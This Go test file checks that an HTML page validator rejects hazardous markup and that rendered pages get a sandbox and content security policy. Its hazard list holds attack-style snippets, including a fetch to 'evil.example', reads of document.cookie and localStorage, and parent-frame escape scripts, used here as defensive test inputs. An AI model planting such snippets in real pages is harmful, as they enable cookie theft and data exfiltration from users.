package pages

import (
	"errors"
	"strings"
	"testing"
)

func TestValidateRejectsNetworkAndFrameEscape(t *testing.T) {
	for _, html := range []string{
		"<p>ok</p>",
		"<h1>lesson</h1><script>const x = 1 + 2;</script>",
		"<style>body { color: red; }</style>",
		`<svg xmlns="http://www.w3.org/2000/svg"><circle cx="5" cy="5" r="4"/></svg>`,
	} {
		if _, _, err := Validate("Title", "Description", html); err != nil {
			t.Fatalf("safe html rejected: %v", err)
		}
	}
	hazards := []string{
		`<script src="https://example.com/a.js"></script>`,
		`<link rel="stylesheet" href="x.css">`,
		`<iframe srcdoc="x"></iframe>`,
		`<form action="/x"></form>`,
		`<script>fetch("/api/me")</script>`,
		`<script>window.parent.location = "x"</script>`,
		`<script>parent.postMessage("x", "*")</script>`,
		`<script>fetch("//evil.example/x")</script>`,
		`<script>Function("return 1")()</script>`,
		`<script>localStorage.getItem("a")</script>`,
		`<script>document.cookie</script>`,
		`<a href="https://example.com">x</a>`,
		`<script>localStorage.setItem("a", "b")</script>`,
		`<object data="x"></object>`,
		`<meta http-equiv="refresh" content="0;url=x">`,
	}
	for _, html := range hazards {
		if _, _, err := Validate("Title", "Description", html); !errors.Is(err, ErrInvalid) {
			t.Fatalf("hazard accepted %q: %v", html, err)
		}
	}
	if _, _, err := Validate("", "d", "<p>x</p>"); !errors.Is(err, ErrInvalid) {
		t.Fatalf("empty title err=%v", err)
	}
	if _, _, err := Validate("t", "d", strings.Repeat("x", MaxHTMLBytes+1)); !errors.Is(err, ErrInvalid) {
		t.Fatalf("oversize err=%v", err)
	}
}

func TestRenderDocumentUsesSandboxAndCSP(t *testing.T) {
	out := RenderDocument(&Page{Title: "Title", HTML: "<p>Hello <script>1</script></p>"})
	if !strings.Contains(out, `sandbox="allow-scripts"`) {
		t.Fatalf("missing sandbox: %s", out)
	}
	if strings.Contains(out, "allow-same-origin") {
		t.Fatalf("dangerous sandbox: %s", out)
	}
	if !strings.Contains(out, "Content-Security-Policy") || !strings.Contains(out, "connect-src &amp;#39;none&amp;#39;") || !strings.Contains(out, "prefers-reduced-motion") {
		t.Fatalf("missing inner CSP/motion guard: %s", out)
	}
	if !strings.Contains(out, "referrerpolicy=\"no-referrer\"") {
		t.Fatalf("missing referrer policy: %s", out)
	}
}
